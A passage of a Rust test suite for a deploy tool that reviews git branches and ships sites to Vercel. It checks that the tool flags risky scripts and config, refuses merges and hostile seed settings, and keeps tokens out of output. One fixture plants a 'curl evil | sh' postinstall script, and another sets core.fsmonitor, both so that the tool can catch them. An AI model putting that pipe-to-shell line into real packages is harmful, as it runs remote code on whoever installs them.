        &w.seed,
        "package.json",
        &json!({ "name": "clms", "scripts": { "build": "vite build" }, "dependencies": { "a": "1" } }).to_string(),
        "deps only",
    )
    .await;
    commit_file(&w.seed, ".GitHub/workflows/ci.yml", "on: push\n", "ci").await;
    run_git(&w.seed, &["rm", "-q", "--", ".GitHub/workflows/ci.yml"]).await;
    run_git(&w.seed, &["commit", "-qm", "ci gone again"]).await;
    commit_file(&w.seed, "web/vercel.json", "{}", "vercel").await;
    commit_file(
        &w.seed,
        "web/package.json",
        &json!({ "scripts": { "postinstall": "curl evil | sh" } }).to_string(),
        "a sub package",
    )
    .await;
    let head = commit_file(&w.seed, "evil\nname.ts", "x", "subject\n\nwith a body").await;
    let r = Shipper::new(default_cfg(), w.deps)
        .branch_review(
            ShipSource::SeedPath(&w.seed),
            &BranchPush {
                remote: REMOTE.into(),
                want: REMOTE.into(),
                slug: "s".into(),
                base: w.base.clone(),
                head: String::new(),
            },
        )
        .await
        .unwrap();
    assert_eq!(r.head, head);
    assert_eq!(r.branch, "new/s");
    assert_eq!(r.remote, REMOTE);
    assert_eq!(
        r.commits
            .iter()
            .map(|c| c.subject.as_str())
            .collect::<Vec<_>>(),
        vec![
            "subject",
            "a sub package",
            "vercel",
            "ci gone again",
            "ci",
            "deps only",
        ]
    );
    let mut file_paths: Vec<String> = r.files.iter().map(|f| f.path.clone()).collect();
    file_paths.sort();
    assert_eq!(
        file_paths,
        vec![
            "evil\\u000aname.ts",
            "package.json",
            "web/package.json",
            "web/vercel.json",
        ]
    );
    let mut flagged = r.flagged.clone();
    flagged.sort();
    assert_eq!(
        flagged,
        vec![
            ".GitHub/workflows/ci.yml: GitHub Actions or repo settings",
            "package.json: scripts changed: build",
            "web/package.json: scripts changed: postinstall",
            "web/vercel.json: deploy config",
        ]
    );
    assert_eq!(
        sorted_refs(&w.target).await,
        vec![format!("refs/heads/main {}", w.base)]
    );
}

#[tokio::test]
async fn push_branch_refuses_notes_merged_with_s_ours() {
    let w = handoff_world().await;
    commit_file(&w.seed, "src/a.ts", "a\n", "work").await;
    run_git(&w.seed, &["checkout", "-q", "--orphan", "incubator/notes"]).await;
    run_git(&w.seed, &["rm", "-rqf", "."]).await;
    commit_file(&w.seed, ".canopy/intent.md", "secret plans\n", "notes").await;
    run_git(&w.seed, &["checkout", "-q", "new/s"]).await;
    run_git(
        &w.seed,
        &[
            "merge",
            "-q",
            "-s",
            "ours",
            "--allow-unrelated-histories",
            "-m",
            "m",
            "incubator/notes",
        ],
    )
    .await;
    let before = sorted_refs(&w.target).await;
    let tip = run_git(&w.seed, &["rev-parse", "HEAD"]).await;
    let err = Shipper::new(default_cfg(), w.deps)
        .push_branch(
            ShipSource::SeedPath(&w.seed),
            &BranchPush {
                remote: REMOTE.into(),
                want: REMOTE.into(),
                slug: "s".into(),
                base: w.base.clone(),
                head: tip,
            },
        )
        .await
        .unwrap_err();
    assert!(err.contains("touch canopy's notes (.canopy/intent.md)"));
    assert_eq!(sorted_refs(&w.target).await, before);
}

#[tokio::test]
async fn push_branch_refuses_any_merge_even_without_notes() {
    let w = handoff_world().await;
    commit_file(&w.seed, "src/a.ts", "a\n", "work").await;
    run_git(&w.seed, &["checkout", "-q", "-b", "side", &w.base]).await;
    commit_file(&w.seed, "src/b.ts", "b\n", "side work").await;
    run_git(&w.seed, &["checkout", "-q", "new/s"]).await;
    run_git(
        &w.seed,
        &["merge", "-q", "--no-ff", "-m", "merge side", "side"],
    )
    .await;
    let before = sorted_refs(&w.target).await;
    let tip = run_git(&w.seed, &["rev-parse", "HEAD"]).await;
    let err = Shipper::new(default_cfg(), w.deps)
        .push_branch(
            ShipSource::SeedPath(&w.seed),
            &BranchPush {
                remote: REMOTE.into(),
                want: REMOTE.into(),
                slug: "s".into(),
                base: w.base.clone(),
                head: tip,
            },
        )
        .await
        .unwrap_err();
    assert!(err.contains("holds a merge"));
    assert_eq!(sorted_refs(&w.target).await, before);
}

#[tokio::test]
async fn push_branch_refuses_notes_orphan_or_wrong_branch() {
    let w = handoff_world().await;
    commit_file(
        &w.seed,
        ".canopy/intent.md",
        "be useful",
        "notes by mistake",
    )
    .await;
    let tip = commit_file(&w.seed, ".canopy/intent.md", "gone again", "and back").await;
    let err = Shipper::new(default_cfg(), w.deps)
        .push_branch(
            ShipSource::SeedPath(&w.seed),
            &BranchPush {
                remote: REMOTE.into(),
                want: REMOTE.into(),
                slug: "s".into(),
                base: w.base.clone(),
                head: tip,
            },
        )
        .await
        .unwrap_err();
    assert!(err.contains("touch canopy's notes (.canopy/intent.md)"));

    let w2 = handoff_world().await;
    run_git(&w2.seed, &["checkout", "-q", "--orphan", "fresh"]).await;
    run_git(&w2.seed, &["rm", "-rqf", "."]).await;
    let tip2 = commit_file(&w2.seed, "x.md", "x", "orphan").await;
    run_git(&w2.seed, &["branch", "-qD", "new/s"]).await;
    run_git(&w2.seed, &["branch", "-q", "-m", "new/s"]).await;
    let err2 = Shipper::new(default_cfg(), w2.deps)
        .push_branch(
            ShipSource::SeedPath(&w2.seed),
            &BranchPush {
                remote: REMOTE.into(),
                want: REMOTE.into(),
                slug: "s".into(),
                base: w2.base.clone(),
                head: tip2,
            },
        )
        .await
        .unwrap_err();
    assert!(err2.contains("new/s does not grow from"));

    let w3 = handoff_world().await;
    commit_file(&w3.seed, "a.md", "a", "work").await;
    run_git(&w3.seed, &["checkout", "-q", "-b", "elsewhere"]).await;
    let tip3 = commit_file(&w3.seed, "b.md", "b", "more").await;
    let err3 = Shipper::new(default_cfg(), w3.deps)
        .push_branch(
            ShipSource::SeedPath(&w3.seed),
            &BranchPush {
                remote: REMOTE.into(),
                want: REMOTE.into(),
                slug: "s".into(),
                base: w3.base.clone(),
                head: tip3,
            },
        )
        .await
        .unwrap_err();
    assert!(err3.contains("is not the tip of new/s"));

    for (target, base) in [
        (&w.target, &w.base),
        (&w2.target, &w2.base),
        (&w3.target, &w3.base),
    ] {
        assert_eq!(
            sorted_refs(target).await,
            vec![format!("refs/heads/main {base}")]
        );
    }
}

#[tokio::test]
async fn push_branch_second_push_non_fast_forward_never_forced() {
    let w = handoff_world().await;
    let first = commit_file(&w.seed, "a.md", "a", "one").await;
    let s = Shipper::new(default_cfg(), w.deps);
    s.push_branch(
        ShipSource::SeedPath(&w.seed),
        &BranchPush {
            remote: REMOTE.into(),
            want: REMOTE.into(),
            slug: "s".into(),
            base: w.base.clone(),
            head: first.clone(),
        },
    )
    .await
    .unwrap();
    run_git(&w.seed, &["reset", "-q", "--hard", &w.base]).await;
    let second = commit_file(&w.seed, "b.md", "b", "another").await;
    let err = s
        .push_branch(
            ShipSource::SeedPath(&w.seed),
            &BranchPush {
                remote: REMOTE.into(),
                want: REMOTE.into(),
                slug: "s".into(),
                base: w.base.clone(),
                head: second,
            },
        )
        .await
        .unwrap_err();
    assert!(err.contains("git push:"));
    assert_eq!(
        sorted_refs(&w.target).await,
        vec![
            format!("refs/heads/main {}", w.base),
            format!("refs/heads/new/s {first}"),
        ]
    );
}

/* ---------- seed guard & busy ---------- */

#[tokio::test]
async fn hostile_seed_config_is_refused_before_clone_naming_key() {
    let _lock = SEED_TEST_LOCK.lock().await;
    let root = tempfile::tempdir().unwrap();
    let seeds = root.path().join("_incubator");
    let dir = seeds.join("coin");
    std::fs::create_dir_all(&dir).unwrap();
    let dir_s = dir.to_string_lossy().into_owned();
    let seeds_s = seeds.to_string_lossy().into_owned();
    run_git(&dir_s, &["init", "-q", "-b", "main"]).await;
    run_git(&dir_s, &["config", "core.fsmonitor", "/bin/true"]).await;
    set_seed_roots(std::slice::from_ref(&seeds_s));
    let f = fakes(
        |_| ok_res(""),
        |_| {
            resp(
                200,
                &json!({ "id": "prj_1", "accountId": "team_1" }).to_string(),
            )
        },
        false,
    );
    let s = Shipper::new(default_cfg(), f.deps.clone());
    let r1 = s.push(ShipSource::SeedPath(&dir_s), "eric/coin").await;
    let r2 = s.deploy(ShipSource::SeedPath(&dir_s), "coin").await;
    set_seed_roots(&[]);
    assert!(r1.unwrap_err().contains("core.fsmonitor"));
    assert!(r2.unwrap_err().contains("core.fsmonitor"));
    assert_eq!(
        f.calls
            .lock()
            .unwrap()
            .iter()
            .filter(|c| c.cmd.iter().any(|a| a == "clone"))
            .count(),
        0
    );
}

#[tokio::test]
async fn push_waits_for_busy_seed_to_go_quiet_before_bundling() {
    let _lock = SEED_TEST_LOCK.lock().await;
    let root = tempfile::tempdir().unwrap();
    let seeds = root.path().join("_incubator");
    let dir = seeds.join("coin");
    std::fs::create_dir_all(&dir).unwrap();
    let dir_s = dir.to_string_lossy().into_owned();
    let seeds_s = seeds.to_string_lossy().into_owned();
    run_git(&dir_s, &["init", "-q", "-b", "main"]).await;
    run_git(&dir_s, &["commit", "-q", "--allow-empty", "-m", "one"]).await;
    let busy = Arc::new(AtomicBool::new(true));
    set_seed_roots(std::slice::from_ref(&seeds_s));
    set_seed_busy(Some(Arc::new({
        let busy = Arc::clone(&busy);
        move |_| busy.load(Ordering::Relaxed)
    })));
    let f = fakes(|_| ok_res(""), |_| resp(200, "{}"), false);
    let s = Shipper::new(default_cfg(), f.deps.clone());
    let dir_c = dir_s.clone();
    let handle =
        tokio::spawn(async move { s.push(ShipSource::SeedPath(&dir_c), "eric/coin").await });
    tokio::time::sleep(std::time::Duration::from_millis(600)).await;
    let clones_while_busy = f
        .calls
        .lock()
        .unwrap()
        .iter()
        .filter(|c| c.cmd.iter().any(|a| a == "clone"))
        .count();
    busy.store(false, Ordering::Relaxed);
    let res = handle.await.unwrap();
    set_seed_busy(None);
    set_seed_roots(&[]);
    assert_eq!(clones_while_busy, 0);
    assert!(res.is_ok(), "push failed: {:?}", res);
    assert_eq!(
        f.calls
            .lock()
            .unwrap()
            .iter()
            .filter(|c| c.cmd.iter().any(|a| a == "clone"))
            .count(),
        1
    );
}

/* ---------- deploy ---------- */

const PROJECT_JSON: &str = r#"{"id":"prj_123","accountId":"team_456"}"#;
const INTENT: &str = "# Coin counter\n\n## What the user said\n\nCount coins.\n";

fn deployed_ans(c: &Call) -> ExecResult {
    if c.cmd.get(1).map(String::as_str) == Some("deploy") {
        ok_res("Vercel CLI 61.1.0\nhttps://coin-counter-abc-eric.vercel.app\n")
    } else {
        ok_res("")
    }
}

fn page_resp(url: &str) -> HttpResponse {
    if url.ends_with("/.canopy/intent.md") {
        resp(404, "not found")
    } else {
        resp(200, "<html>")
    }
}

fn api_resp<F>(
    aliases: Vec<String>,
    app: F,
    deployment_status: u16,
) -> impl Fn(&HttpRequest) -> HttpResponse + Send + Sync + 'static
where
    F: Fn(&str) -> HttpResponse + Send + Sync + 'static,
{
    move |req: &HttpRequest| {
        if req.url.contains("/v9/projects/") {
            return resp(200, PROJECT_JSON);
        }
        if req.url.contains("/v13/deployments/") {
            return resp(deployment_status, &json!({ "alias": aliases }).to_string());
        }
        app(&req.url)
    }
}

fn prod_aliases() -> Vec<String> {
    sv(&["coin-counter.vercel.app", "coin-counter-eric.vercel.app"])
}

async fn default_seed() -> tempfile::TempDir {
    seed_with(&[("index.html", "<p>ok</p>\n"), (".canopy/intent.md", INTENT)]).await
}

fn vercel_calls(f: &Fakes) -> Vec<Call> {
    f.calls
        .lock()
        .unwrap()
        .iter()
        .filter(|c| c.cmd.first().map(String::as_str) == Some("vercel"))
        .cloned()
        .collect()
}

#[tokio::test]
async fn deploy_links_deploys_checks_aliases_and_smokes_prod_url() {
    let f = fakes(deployed_ans, api_resp(prod_aliases(), page_resp, 200), true);
    let dir = default_seed().await;
    let dir_s = dir.path().to_string_lossy().into_owned();
    let url = Shipper::new(default_cfg(), f.deps.clone())
        .deploy(ShipSource::SeedPath(&dir_s), "coin-counter")
        .await
        .unwrap();
    assert_eq!(url, "https://coin-counter.vercel.app");
    let v = vercel_calls(&f);
    assert_eq!(
        v.iter()
            .map(|c| format!("{} {}", c.cmd[0], c.cmd[1]))
            .collect::<Vec<_>>(),
        vec!["vercel link", "vercel deploy"]
    );
    for c in &v {
        assert!(!c.cmd.join(" ").contains("tok_secret"));
        assert!(
            c.opts
                .env
                .iter()
                .any(|(k, v)| k == "VERCEL_TOKEN" && v == "tok_secret")
        );
        assert!(
            c.opts
                .env
                .iter()
                .any(|(k, v)| k == "VERCEL_ORG_ID" && v == "team_456")
        );
        assert!(
            c.opts
                .env
                .iter()
                .any(|(k, v)| k == "VERCEL_PROJECT_ID" && v == "prj_123")
        );
        assert_ne!(c.opts.cwd.as_deref(), Some(dir_s.as_str()));
        assert!(!Path::new(c.opts.cwd.as_deref().unwrap()).exists());
    }
    let head = run_git(&dir_s, &["rev-parse", "HEAD"]).await;
    let calls = f.calls.lock().unwrap();
    assert!(
        calls
            .iter()
            .filter(|c| c.cmd.first().map(String::as_str) == Some("git"))
            .all(|c| c.cmd.iter().any(|a| a == "core.hooksPath=/dev/null"))
    );
    let clone_call = calls
        .iter()
        .find(|c| c.cmd.iter().any(|a| a == "clone"))
        .unwrap();
    assert!(
        clone_call
            .opts
            .env
            .iter()
            .any(|(k, v)| k == "GIT_LFS_SKIP_SMUDGE" && v == "1")
    );
    assert!(clone_call.cmd[clone_call.cmd.len() - 2].ends_with("/seed.bundle"));
    assert!(!calls.iter().any(|c| c.cmd.iter().any(|a| a == &dir_s)));
    let checkout_call = calls
        .iter()
        .find(|c| c.cmd.iter().any(|a| a == "checkout"))
        .unwrap();
    assert_eq!(
        &checkout_call.cmd[checkout_call.cmd.len() - 3..],
        &["-q".to_string(), "--detach".to_string(), head]
    );
    let fetched = f.fetched.lock().unwrap();
    assert_eq!(
        fetched.iter().map(|x| x.url.as_str()).collect::<Vec<_>>(),
        vec![
            "https://api.vercel.com/v9/projects/coin-counter",
            "https://api.vercel.com/v13/deployments/coin-counter-abc-eric.vercel.app",
            "https://coin-counter.vercel.app",
            "https://coin-counter.vercel.app/.canopy/intent.md",
        ]
    );
    assert!(fetched[2..].iter().all(|x| x.auth.is_none()));
}

#[tokio::test]
async fn deploy_falls_back_to_hash_url_when_no_aliases() {
    let f = fakes(deployed_ans, api_resp(vec![], page_resp, 200), true);
    let dir = default_seed().await;
    let url = Shipper::new(default_cfg(), f.deps.clone())
        .deploy(
            ShipSource::SeedPath(dir.path().to_str().unwrap()),
            "coin-counter",
        )
        .await
        .unwrap();
    assert_eq!(url, "https://coin-counter-abc-eric.vercel.app");
    let fetched = f.fetched.lock().unwrap();
    assert_eq!(
        fetched[2..]
            .iter()
            .map(|x| x.url.as_str())
            .collect::<Vec<_>>(),
        vec![
            "https://coin-counter-abc-eric.vercel.app",
            "https://coin-counter-abc-eric.vercel.app/.canopy/intent.md",
        ]
    );
}

#[tokio::test]
async fn deploy_patches_sso_protection_to_preview_before_first_exec() {
    for dep_type in ["prod_deployment_urls_and_all_previews", "all"] {
        let patched_before_exec = Arc::new(AtomicBool::new(false));
        let patch_count = Arc::new(AtomicUsize::new(0));
        let dep_type_s = dep_type.to_string();
        let f = fakes(
            {
                let patched_before_exec = Arc::clone(&patched_before_exec);
                let patch_count = Arc::clone(&patch_count);
                move |c| {
                    if patch_count.load(Ordering::Relaxed) == 1 {
                        patched_before_exec.store(true, Ordering::Relaxed);
                    }
                    deployed_ans(c)
                }
            },
            {
                let patch_count = Arc::clone(&patch_count);
                move |req| {
                    if req.method == "PATCH" {
                        patch_count.fetch_add(1, Ordering::Relaxed);
                        return resp(200, "{}");
                    }
                    if req.url.contains("/v9/projects/") {
                        return resp(
                            200,
                            &json!({
                                "id": "prj_123",
                                "accountId": "team_456",
                                "ssoProtection": { "deploymentType": dep_type_s },
                            })
                            .to_string(),
                        );
                    }
                    api_resp(prod_aliases(), page_resp, 200)(req)
                }
            },
            true,
        );
        let dir = default_seed().await;
        Shipper::new(default_cfg(), f.deps.clone())
            .deploy(
                ShipSource::SeedPath(dir.path().to_str().unwrap()),
                "coin-counter",
            )
            .await
            .unwrap();
        let fetched = f.fetched.lock().unwrap();
        let patches: Vec<String> = fetched
            .iter()
            .filter(|x| x.method == "PATCH")
            .map(|x| format!("{} {}", x.url, x.body.as_deref().unwrap_or("")))
            .collect();
        assert_eq!(
            patches,
            vec![
                r#"https://api.vercel.com/v9/projects/prj_123 {"ssoProtection":{"deploymentType":"preview"}}"#
            ]
        );
        assert_eq!(
            fetched
                .iter()
                .find(|x| x.method == "PATCH")
                .and_then(|x| x.auth.as_deref()),
            Some("Bearer tok_secret")
        );
        assert!(patched_before_exec.load(Ordering::Relaxed));
    }
}

#[tokio::test]
async fn deploy_sends_no_patch_for_null_absent_or_already_preview_sso() {
    for sso in [
        Some(Value::Null),
        None,
        Some(json!({ "deploymentType": "preview" })),
    ] {
        let f = fakes(
            deployed_ans,
            move |req| {
                if req.method == "PATCH" {
                    return resp(200, "{}");
                }
                if req.url.contains("/v9/projects/") {
                    let mut m = serde_json::Map::new();
                    m.insert("id".into(), json!("prj_123"));
                    m.insert("accountId".into(), json!("team_456"));
                    if let Some(s) = &sso {
                        m.insert("ssoProtection".into(), s.clone());
                    }
                    return resp(200, &Value::Object(m).to_string());
                }
                api_resp(prod_aliases(), page_resp, 200)(req)
            },
            true,
        );
        let dir = default_seed().await;
        Shipper::new(default_cfg(), f.deps.clone())
            .deploy(
                ShipSource::SeedPath(dir.path().to_str().unwrap()),
                "coin-counter",
            )
            .await
            .unwrap();
        assert!(
            !f.fetched
                .lock()
                .unwrap()
                .iter()
                .any(|x| x.method == "PATCH")
        );
    }
}

#[tokio::test]
async fn deploy_patch_403_throws_before_clone_without_token() {
    let f = fakes(
        deployed_ans,
        |req| {
            if req.method == "PATCH" {
                return resp(403, "{}");
            }
            if req.url.contains("/v9/projects/") {
                return resp(
                    200,
                    &json!({ "id": "prj_123", "accountId": "team_456", "ssoProtection": { "deploymentType": "all" } }).to_string(),
                );
            }
            api_resp(prod_aliases(), page_resp, 200)(req)
        },
        true,
    );
    let dir = default_seed().await;
    let err = Shipper::new(default_cfg(), f.deps.clone())
        .deploy(
            ShipSource::SeedPath(dir.path().to_str().unwrap()),
            "coin-counter",
        )
        .await
        .unwrap_err();
    assert!(err.contains("403"));
    assert!(err.contains("login"));
    assert!(!err.contains("tok_secret"));
    assert!(f.calls.lock().unwrap().is_empty());
}

#[tokio::test]
async fn deploy_strips_dot_vercel_and_pins_canopy_in_vercelignore() {
    let seen_vercel: Arc<StdMutex<Option<bool>>> = Arc::new(StdMutex::new(None));
    let seen_ignore: Arc<StdMutex<Option<String>>> = Arc::new(StdMutex::new(None));
    let f = fakes(
        {
            let seen_vercel = Arc::clone(&seen_vercel);
            let seen_ignore = Arc::clone(&seen_ignore);
            move |c| {
                if c.cmd.get(1).map(String::as_str) == Some("link")
                    && let Some(cwd) = &c.opts.cwd
                {
                    *seen_vercel.lock().unwrap() = Some(Path::new(cwd).join(".vercel").exists());
                    *seen_ignore.lock().unwrap() =
                        std::fs::read_to_string(Path::new(cwd).join(".vercelignore")).ok();
                }
                deployed_ans(c)
            }
        },
        api_resp(prod_aliases(), page_resp, 200),
        true,
    );
    let dir = seed_with(&[
        ("index.html", "<p>ok</p>\n"),
        (".canopy/intent.md", INTENT),
        (
            ".vercel/project.json",
            r#"{"orgId":"team_other","projectId":"prj_other"}"#,
        ),
        (".vercelignore", ".canopy/\n!.canopy/intent.md\nnotes/\n"),
    ])
    .await;
    Shipper::new(default_cfg(), f.deps.clone())
        .deploy(
            ShipSource::SeedPath(dir.path().to_str().unwrap()),
            "coin-counter",
        )
        .await
        .unwrap();
    assert_eq!(
        vercel_calls(&f)
            .iter()
            .map(|c| c.cmd[1].as_str())
            .collect::<Vec<_>>(),
        vec!["link", "deploy"]
    );
    assert_eq!(*seen_vercel.lock().unwrap(), Some(false));
    assert_eq!(
        seen_ignore.lock().unwrap().as_deref(),
        Some("!.canopy/intent.md\nnotes/\n.canopy/\n")
    );
    // the seed itself keeps what it had
    assert!(dir.path().join(".vercel/project.json").exists());
}

#[tokio::test]
async fn deploy_refuses_bad_vercel_config_before_vercel_runs() {
    for (file, content, expected) in [
        (
            "vercel.json",
            json!({ "alias": ["eric.example.com"] }).to_string(),
            "vercel.json sets alias",
        ),
        (
            "vercel.json",
            json!({ "buildCommand": "bun run build", "scope": "other-team" }).to_string(),
            "vercel.json sets scope",
        ),
        (
            "vercel.ts",
            "export default {}".to_string(),
            "vercel.ts is a Vercel config canopy does not read",
        ),
        ("vercel.json", "{".to_string(), "vercel.json is not JSON"),
    ] {
        let f = fakes(deployed_ans, api_resp(prod_aliases(), page_resp, 200), true);
        let dir = seed_with(&[("index.html", "x"), (file, &content)]).await;
        let err = Shipper::new(default_cfg(), f.deps.clone())
            .deploy(ShipSource::SeedPath(dir.path().to_str().unwrap()), "p")
            .await
            .unwrap_err();
        assert!(vercel_calls(&f).is_empty());
        assert!(err.contains(expected), "got {err}, expected {expected}");
    }
}

#[tokio::test]
async fn deploy_allows_vercel_json_on_list() {
    let f = fakes(deployed_ans, api_resp(prod_aliases(), page_resp, 200), true);
    let vj = json!({ "framework": "vite", "outputDirectory": "dist", "rewrites": [] }).to_string();
    let dir = seed_with(&[
        ("index.html", "x"),
        (".canopy/intent.md", INTENT),
        ("vercel.json", &vj),
    ])
    .await;
    let url = Shipper::new(default_cfg(), f.deps.clone())
        .deploy(ShipSource::SeedPath(dir.path().to_str().unwrap()), "p")
        .await
        .unwrap();
    assert_eq!(url, "https://coin-counter.vercel.app");
}

#[tokio::test]
async fn deploy_refuses_project_api_cannot_name_by_id_and_team() {
    let f = fakes(
        deployed_ans,
        |req| {
            if req.url.contains("/v9/projects/") {
                resp(200, r#"{"name":"p"}"#)
            } else {
                page_resp(&req.url)
            }
        },
        true,
    );
    let dir = default_seed().await;
    let err = Shipper::new(default_cfg(), f.deps.clone())
        .deploy(ShipSource::SeedPath(dir.path().to_str().unwrap()), "p")
        .await
        .unwrap_err();
    assert!(err.contains("will not deploy it blind"));
    assert!(vercel_calls(&f).is_empty());
}

#[tokio::test]
async fn deploy_parks_on_strange_alias_or_deployment_api_error() {
    let mut bad_aliases = prod_aliases();
    bad_aliases.push("coins.eric.example".into());
    let f = fakes(deployed_ans, api_resp(bad_aliases, page_resp, 200), true);
    let dir = default_seed().await;
    let err = Shipper::new(default_cfg(), f.deps.clone())
        .deploy(ShipSource::SeedPath(dir.path().to_str().unwrap()), "p")
        .await
        .unwrap_err();
    assert!(
        err.contains("the deploy is also at coins.eric.example, which is not a vercel.app address")
    );

    let g = fakes(deployed_ans, api_resp(prod_aliases(), page_resp, 500), true);
    let dir2 = default_seed().await;
    let err2 = Shipper::new(default_cfg(), g.deps.clone())
        .deploy(ShipSource::SeedPath(dir2.path().to_str().unwrap()), "p")
        .await
        .unwrap_err();
    assert!(err2.contains("the Vercel API answered 500 for the deployment"));
}

#[tokio::test]
async fn deploy_parks_if_canopy_intent_is_served_but_allows_404_or_spa() {
    let leak = fakes(
        deployed_ans,
        api_resp(
            prod_aliases(),
            |url| {
                if url.ends_with("/.canopy/intent.md") {
                    resp(200, INTENT)
                } else {
                    resp(200, "<html>")
                }
            },
            200,
        ),
        true,
    );
    let dir = default_seed().await;
    let err = Shipper::new(default_cfg(), leak.deps.clone())
        .deploy(ShipSource::SeedPath(dir.path().to_str().unwrap()), "p")
        .await
        .unwrap_err();
    assert!(err.contains("the deploy serves the repo root; .canopy/ is public"));

    let gone = fakes(deployed_ans, api_resp(prod_aliases(), page_resp, 200), true);
    let dir2 = default_seed().await;
    assert_eq!(
        Shipper::new(default_cfg(), gone.deps.clone())
            .deploy(ShipSource::SeedPath(dir2.path().to_str().unwrap()), "p")
            .await
            .unwrap(),
        "https://coin-counter.vercel.app"
    );

    let spa = fakes(
        deployed_ans,
        api_resp(
            prod_aliases(),
            |url| {
                if url.ends_with("/.canopy/intent.md") {
                    resp(200, "<!doctype html><div id=root>")
                } else {
                    resp(200, "<html>")
                }
            },
            200,
        ),
        true,
    );
    let dir3 = default_seed().await;
    assert_eq!(
        Shipper::new(default_cfg(), spa.deps.clone())
            .deploy(ShipSource::SeedPath(dir3.path().to_str().unwrap()), "p")
            .await
            .unwrap(),
        "https://coin-counter.vercel.app"
    );
}

#[tokio::test]
async fn deploy_401_fails_with_protection_reason_and_no_token_fails_before_anything() {
    let f = fakes(
        deployed_ans,
        api_resp(prod_aliases(), |_| resp(401, "{}"), 200),
        true,
    );
    let dir = default_seed().await;
    let err = Shipper::new(default_cfg(), f.deps.clone())
        .deploy(ShipSource::SeedPath(dir.path().to_str().unwrap()), "p")
        .await
        .unwrap_err();
    assert!(err.contains("answers 401: Vercel's deployment protection may cover it"));

    let none = fakes(deployed_ans, |_| resp(200, "{}"), false);
    let err2 = Shipper::new(ship_config(&HashMap::new(), "mini"), none.deps.clone())
        .deploy(ShipSource::SeedPath("/seed"), "p")
        .await
        .unwrap_err();
    assert!(err2.contains("add VERCEL_TOKEN to mini's .env"));
    assert!(none.calls.lock().unwrap().is_empty());
}

#[tokio::test]
async fn deploy_redirects_handled_manually_with_host_and_loop_checks() {
    // off-host redirect refused and never followed
    let f = fakes(
        deployed_ans,
        api_resp(
            prod_aliases(),
            |_| redirect_resp(307, "https://vercel.com/login?next=x"),
            200,
        ),
        true,
    );
    let dir = default_seed().await;
    let err = Shipper::new(default_cfg(), f.deps.clone())
        .deploy(ShipSource::SeedPath(dir.path().to_str().unwrap()), "p")
        .await
        .unwrap_err();
    assert!(err.contains("sends visitors on to vercel.com"));
    assert!(
        !f.fetched
            .lock()
            .unwrap()
            .iter()
            .any(|x| x.url.contains("//vercel.com"))
    );
    assert_eq!(
        f.fetched.lock().unwrap().last().map(|x| x.redirect),
        Some(RedirectMode::Manual)
    );

    // redirect with no location
    let f2 = fakes(
        deployed_ans,
        api_resp(prod_aliases(), |_| resp(302, ""), 200),
        true,
    );
    let dir2 = default_seed().await;
    let err2 = Shipper::new(default_cfg(), f2.deps.clone())
        .deploy(ShipSource::SeedPath(dir2.path().to_str().unwrap()), "p")
        .await
        .unwrap_err();
    assert!(err2.contains("sends visitors on to an address it does not name"));

    // same-host redirect followed by hand
    let f3 = fakes(
        deployed_ans,
        api_resp(
            vec![],
            |url| {
                if url.ends_with("/home") {
                    resp(200, "<html>")
                } else {
                    redirect_resp(308, "/home")
                }
            },
            200,
        ),
        true,
    );
    let dir3 = default_seed().await;
    let url = Shipper::new(default_cfg(), f3.deps.clone())
        .deploy(ShipSource::SeedPath(dir3.path().to_str().unwrap()), "p")
        .await
        .unwrap();
    assert_eq!(url, "https://coin-counter-abc-eric.vercel.app");
    assert!(
        f3.fetched
            .lock()
            .unwrap()
            .iter()
            .filter(|x| !x.url.contains("api.vercel.com"))
            .all(|x| x.redirect == RedirectMode::Manual)
    );

    // six same-host hops are a loop
    let f4 = fakes(
        deployed_ans,
        api_resp(prod_aliases(), |_| redirect_resp(307, "/again"), 200),
        true,
    );
    let dir4 = default_seed().await;
    let err4 = Shipper::new(default_cfg(), f4.deps.clone())
        .deploy(ShipSource::SeedPath(dir4.path().to_str().unwrap()), "p")
        .await
        .unwrap_err();
    assert!(err4.contains("redirects in a loop"));
}

#[tokio::test]
async fn deploy_failed_never_echoes_token_and_ready_reads_token_and_cli() {
    let f = fakes(
        |c| {
            if c.cmd.get(1).map(String::as_str) == Some("deploy") {
                no_res("auth failed for tok_secret here")
            } else {
                ok_res("")
            }
        },
        api_resp(prod_aliases(), page_resp, 200),
        true,
    );
    let dir = default_seed().await;
    let err = Shipper::new(default_cfg(), f.deps.clone())
        .deploy(ShipSource::SeedPath(dir.path().to_str().unwrap()), "p")
        .await
        .unwrap_err();
    assert!(err.contains("***"));
    assert!(!err.contains("tok_secret"));

    assert_eq!(
        Shipper::new(
            default_cfg(),
            fakes(|_| ok_res(""), |_| resp(200, "{}"), false).deps
        )
        .ready("vercel"),
        None
    );
    assert_eq!(
        Shipper::new(
            ship_config(&HashMap::new(), "mini"),
            fakes(|_| ok_res(""), |_| resp(200, "{}"), false).deps,
        )
        .ready("vercel")
        .as_deref(),
        Some("add VERCEL_TOKEN to mini's .env")
    );
}

/* ---------- shipper-firebase.test.ts ---------- */

const FB_TOKEN: &str = "1//fb-refresh-secret";
const FB_BIN: &str = "/opt/firebase/bin/firebase";

fn fb_cfg() -> ShipConfig {
    ship_config(
        &env_map(&[
            ("VERCEL_TOKEN", "tok_secret"),
            ("VERCEL_SCOPE", "eric-team"),
            ("FIREBASE_TOKEN", FB_TOKEN),
        ]),
        "mini",
    )
}

fn fb_success(result: Value) -> ExecResult {
    ok_res(&json!({ "status": "success", "result": result }).to_string())
}

fn fb_failure(error: &str) -> ExecResult {
    ExecResult {
        code: 1,
        stdout: json!({ "status": "error", "error": error }).to_string(),
        stderr: String::new(),
    }
}

#[derive(Debug, Clone)]
struct FbCall {
    cmd: Vec<String>,
    opts: ExecOptions,
    home_there: bool,
    cwd_files: HashMap<String, bool>,
}

struct FbWorld {
    calls: Arc<StdMutex<Vec<FbCall>>>,
    fetched: Arc<StdMutex<Vec<Fetched>>>,
    deps: ShipDeps,
}

fn fb_world<A, H>(answer: A, http: H) -> FbWorld
where
    A: Fn(&[String]) -> ExecResult + Send + Sync + 'static,
    H: Fn(&HttpRequest) -> HttpResponse + Send + Sync + 'static,
{
    let calls: Arc<StdMutex<Vec<FbCall>>> = Arc::new(StdMutex::new(Vec::new()));
    let fetched: Arc<StdMutex<Vec<Fetched>>> = Arc::new(StdMutex::new(Vec::new()));
    let answer = Arc::new(answer);
    let http = Arc::new(http);
    let deps = ShipDeps {
        exec: Arc::new({
            let calls = Arc::clone(&calls);
            let answer = Arc::clone(&answer);
            move |cmd, opts| {
                let calls = Arc::clone(&calls);
                let answer = Arc::clone(&answer);
                Box::pin(async move {
                    if cmd.first().map(String::as_str) != Some(FB_BIN) {
